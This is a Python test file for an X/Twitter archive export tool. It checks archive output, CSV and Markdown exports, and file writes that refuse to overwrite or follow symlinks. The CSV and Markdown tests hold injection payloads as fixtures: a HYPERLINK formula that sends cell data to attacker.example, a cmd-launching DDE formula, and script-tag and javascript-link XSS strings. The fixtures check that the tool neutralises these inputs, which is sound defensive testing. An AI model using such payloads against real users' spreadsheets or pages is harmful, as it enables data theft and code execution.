import csv
import io
import json
import stat
from pathlib import Path

import pytest

from erase_proto.errors import AppError, ErrorCode
from erase_proto.repositories.archive_repository import ArchiveRepository
from erase_proto.repositories.export_repository import ExportRepository
from erase_proto.schemas.archive import Account, Archive, RawArchive
from erase_proto.schemas.settings import UploadSettings
from erase_proto.schemas.text import Lexicon
from erase_proto.services.archive_service import ArchiveService
from erase_proto.services.export_service import CSV_COLUMNS, ExportService


def _tiny_archive(lexicon: Lexicon) -> Archive:
    wrappers = [
        {
            "tweet": {
                "id_str": "2",
                "full_text": 'مرحبا "quoted" back\\slash é 😀 &amp;',
                "created_at": "Mon Jan 15 10:00:00 +0000 2024",
                "favorite_count": "0",
                "entities": {"hashtags": [], "urls": []},
                "truncated": False,
            }
        },
        {
            "tweet": {
                "id_str": "1",
                "full_text": "older but second in the file",
                "created_at": "Sun Jan 14 10:00:00 +0000 2024",
                "favorite_count": "3",
                "entities": {},
            }
        },
    ]
    raw = RawArchive(
        source=Path("."),
        account=Account(account_id="42", username="someone"),
        wrappers=wrappers,
        likes=[],
        deleted_wrappers=[],
    )
    return ArchiveService.build(raw, lexicon)


EXPECTED_TINY = (
    "window.YTD.tweets.part0 = [\n"
    "  {\n"
    '    "tweet": {\n'
    '      "id_str": "2",\n'
    '      "full_text": "مرحبا \\"quoted\\" back\\\\slash é 😀 &amp;",\n'
    '      "created_at": "Mon Jan 15 10:00:00 +0000 2024",\n'
    '      "favorite_count": "0",\n'
    '      "entities": {\n'
    '        "hashtags": [],\n'
    '        "urls": []\n'
    "      },\n"
    '      "truncated": false\n'
    "    }\n"
    "  },\n"
    "  {\n"
    '    "tweet": {\n'
    '      "id_str": "1",\n'
    '      "full_text": "older but second in the file",\n'
    '      "created_at": "Sun Jan 14 10:00:00 +0000 2024",\n'
    '      "favorite_count": "3",\n'
    '      "entities": {}\n'
    "    }\n"
    "  }\n"
    "]"
)


def test_filtered_archive_exact_bytes(lexicon: Lexicon) -> None:
    a = _tiny_archive(lexicon)
    assert [p.id for p in a.posts] == ["1", "2"]
    assert ExportService.filtered_archive(a, {"1", "2"}) == EXPECTED_TINY  # file order, not time order
    assert ExportService.filtered_archive(a, set()) == "window.YTD.tweets.part0 = []"


def test_filtered_archive_roundtrip(archive: Archive, tmp_path: Path, lexicon: Lexicon) -> None:
    ids = {"999999999999999999", "1700000000000000002", "1600000000000000007"}
    text = ExportService.filtered_archive(archive, ids)
    assert text.startswith('window.YTD.tweets.part0 = [\n  {\n    "tweet": {')
    assert not text.endswith("\n")
    assert "الحمد لله" in text and "\\u" not in text
    assert '"favorite_count": "7"' in text  # untouched string counts
    back = ArchiveRepository.parse_ytd(text)
    assert [w["tweet"]["id_str"] for w in back] == ["1700000000000000002", "1600000000000000007", "999999999999999999"]
    assert back[0] == archive.wrapper("1700000000000000002")

    path = ExportRepository.write_filtered_archive(tmp_path / "out", text)
    assert path.read_bytes() == text.encode("utf-8")
    assert len(ArchiveService.load(tmp_path / "out", lexicon, UploadSettings()).posts) == 3


def test_selection_file(archive: Archive) -> None:
    sel = ExportService.selection(
        archive, {"1700000000000000004", "1700000000000000001"}, generated_at="2026-12-13T00:00:00Z"
    )
    data = json.loads(ExportService.json_file(sel))
    assert list(data) == ["version", "account_id", "username", "generated_at", "items"]
    assert data["version"] == 1 and data["account_id"] == "4242" and data["username"] == "erase_test"
    assert data["items"] == [
        {"id": "1700000000000000001", "kind": "post", "repost_of_handle": None},
        {"id": "1700000000000000004", "kind": "repost", "repost_of_handle": "techwriter"},
    ]


def test_csv_has_bom_and_arabic(archive: Archive) -> None:
    primary = {p.id: 0 for p in archive.posts}
    data = ExportService.csv_bytes(archive, primary, {0: "uni · life"}, {"1700000000000000002"})
    assert data.startswith(b"\xef\xbb\xbf")
    rows = list(csv.reader(io.StringIO(data.decode("utf-8-sig"))))
    assert rows[0] == list(CSV_COLUMNS)
    assert len(rows) == 1 + len(archive.posts)
    by_id = {r[0]: r for r in rows[1:]}
    arabic = by_id["1700000000000000002"]
    assert arabic[5] == "الحمد لله على كل حال، يوم جميل في الجامعة"
    assert arabic[6] == "https://x.com/erase_test/status/1700000000000000002"
    assert arabic[7] == "true" and by_id["1700000000000000001"][7] == "false"
    assert arabic[4] == "uni · life"
    assert by_id["1700000000000000003"][2] == "reply"


def test_markdown_threads(archive: Archive) -> None:
    all_ids = {p.id for p in archive.posts}
    md = ExportService.markdown_threads(archive, all_ids)
    assert "Shipping a new CLI today" in md and "Part two" in md
    md = ExportService.markdown_threads(archive, all_ids - {"1700000000000000008"})
    assert "No kept threads." in md


def test_backup_has_full_tweets_and_no_email(archive: Archive, tmp_path: Path) -> None:
    b = ExportService.backup(archive, ["1700000000000000003"], generated_at="x")
    assert b.tweets == [archive.wrapper("1700000000000000003")]
    path = ExportRepository.write_text(tmp_path / "b.json", ExportService.json_file(b))
    text = path.read_text(encoding="utf-8")
    assert "email" not in text and "not-real@example.invalid" not in text
    assert json.loads(text)["account"]["account_id"] == "4242"


def _archive_of(texts: list[str], lexicon: Lexicon, username: str = "erase_test") -> Archive:
    """A self-reply thread: post 1 is the root and each next post replies to the one before."""
    wrappers = []
    for i, text in enumerate(texts, start=1):
        tweet = {"id_str": str(i), "full_text": text, "created_at": f"Mon Jan 15 10:00:{i:02d} +0000 2024"}
        if i > 1:
            tweet |= {"in_reply_to_status_id_str": str(i - 1), "in_reply_to_screen_name": username}
        wrappers.append({"tweet": tweet})
    raw = RawArchive(
        source=Path("."),
        account=Account(account_id="4242", username=username),
        wrappers=wrappers,
        likes=[],
        deleted_wrappers=[],
    )
    return ArchiveService.build(raw, lexicon)


FORMULA_TEXTS = [
    '=HYPERLINK("https://attacker.example/?d="&A1,"click")',
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "+1+1",
    "-2+3",
    "  =1+1",
    "\u00a0=1+1",
    "\t=1+1",
    "\r=1+1",
    "=مرحبا",
    "@friend ana msh 3aref",
]
PLAIN_TEXTS = ["الحمد لله على كل حال", "ana msh 3aref leh keda", "عندي meeting بكرة a=b", "1-0 للأهلي"]


def test_csv_neutralizes_formulas_in_every_text_column(lexicon: Lexicon) -> None:
    archive = _archive_of(FORMULA_TEXTS + PLAIN_TEXTS, lexicon)
    primary = {p.id: 0 for p in archive.posts}
    data = ExportService.csv_bytes(archive, primary, {0: "=cmd|' /C calc'!A0"}, set())
    rows = list(csv.reader(io.StringIO(data.decode("utf-8-sig"), newline="")))[1:]
    text_by_id = {r[0]: r[5] for r in rows}
    for i, text in enumerate(FORMULA_TEXTS, start=1):
        assert text_by_id[str(i)] == "'" + text
    for i, text in enumerate(PLAIN_TEXTS, start=len(FORMULA_TEXTS) + 1):
        assert text_by_id[str(i)] == text
    assert {r[4] for r in rows} == {"'=cmd|' /C calc'!A0"}
    assert {r[3] for r in rows} == {"0"}


MARKDOWN_TEXTS = [
    "Root post with an image ![x](https://attacker.example/px.gif) and [click](javascript:alert(1))",
    "<img src=x onerror=alert(1)> <script>alert(1)</script> &lt;b&gt; كلام",
    "# not a heading\n1. not a list\n    not code\n> not a quote\n---\n===",
    "ana msh 3aref *leh* _keda_ `code` | table | ~~strike~~ \\ back",
    "الحمد لله على كل حال mixed عربي with [link](https://ok.example)",
]


def test_markdown_escapes_post_text_and_username(lexicon: Lexicon) -> None:
    archive = _archive_of(MARKDOWN_TEXTS, lexicon)
    md = ExportService.markdown_threads(archive, {p.id for p in archive.posts})
    lines = md.split("\n")
    assert lines[0] == "# Threads by @erase\\_test"
    assert "!\\[x\\](https://attacker.example/px.gif)" in md
    assert "\\[click\\](javascript:alert(1))" in md
    assert "\\<img src=x onerror=alert(1)\\> \\<script\\>alert(1)\\</script\\> \\<b\\> كلام" in md
    for marker in ("\\# not a heading", "1\\. not a list", "not code", "\\> not a quote", "\\---", "\\==="):
        assert marker in lines
    assert "ana msh 3aref \\*leh\\* \\_keda\\_ \\`code\\` \\| table \\| \\~\\~strike\\~\\~ \\\\ back" in md
    assert "الحمد لله على كل حال mixed عربي with \\[link\\](https://ok.example)" in md
    # The only Markdown link is the https link to the post on X.
    assert [line for line in lines if line.startswith("[")] == ["[Open on X](https://x.com/erase_test/status/1)"]


def test_export_never_silently_overwrites(tmp_path: Path) -> None:
    path = ExportRepository.write_bytes(tmp_path / "out" / "posts.csv", "أول ana".encode())
    assert stat.S_IMODE(path.stat().st_mode) == 0o600
    with pytest.raises(AppError) as e:
        ExportRepository.write_bytes(path, b"second")
    assert e.value.code == ErrorCode.EXPORT_FILE_EXISTS
    assert path.read_bytes() == "أول ana".encode()
    ExportRepository.write_bytes(path, b"second", overwrite=True)
    assert path.read_bytes() == b"second"


def test_export_replaces_a_link_instead_of_writing_through_it(tmp_path: Path) -> None:
    victim = tmp_path / "victim.txt"
    victim.write_text("keep me")
    link = tmp_path / "threads.md"
    link.symlink_to(victim)
    with pytest.raises(AppError) as e:
        ExportRepository.write_text(link, "# Threads")
    assert e.value.code == ErrorCode.EXPORT_FILE_EXISTS
    ExportRepository.write_text(link, "# Threads", overwrite=True)
    assert victim.read_text() == "keep me"
    assert not link.is_symlink() and link.read_text() == "# Threads"


def test_write_files_writes_nothing_when_one_exists(tmp_path: Path) -> None:
    out = tmp_path / "exports"
    files = {
        out / "selection.json": b"{}",
        out / "posts.csv": "مرحبا".encode(),
        ExportRepository.filtered_archive_path(out / "filtered-archive"): b"window.YTD.tweets.part0 = []",
    }
    ExportRepository.write_text(out / "posts.csv", "old")
    assert ExportRepository.existing(files) == [out / "posts.csv"]
    with pytest.raises(AppError) as e:
        ExportRepository.write_files(files)
    assert e.value.code == ErrorCode.EXPORT_FILE_EXISTS
    assert not (out / "selection.json").exists() and (out / "posts.csv").read_text() == "old"
    assert ExportRepository.write_files(files, overwrite=True) == list(files)
    assert (out / "posts.csv").read_bytes() == "مرحبا".encode()
    assert (out / "filtered-archive" / "data" / "tweets.js").is_file()
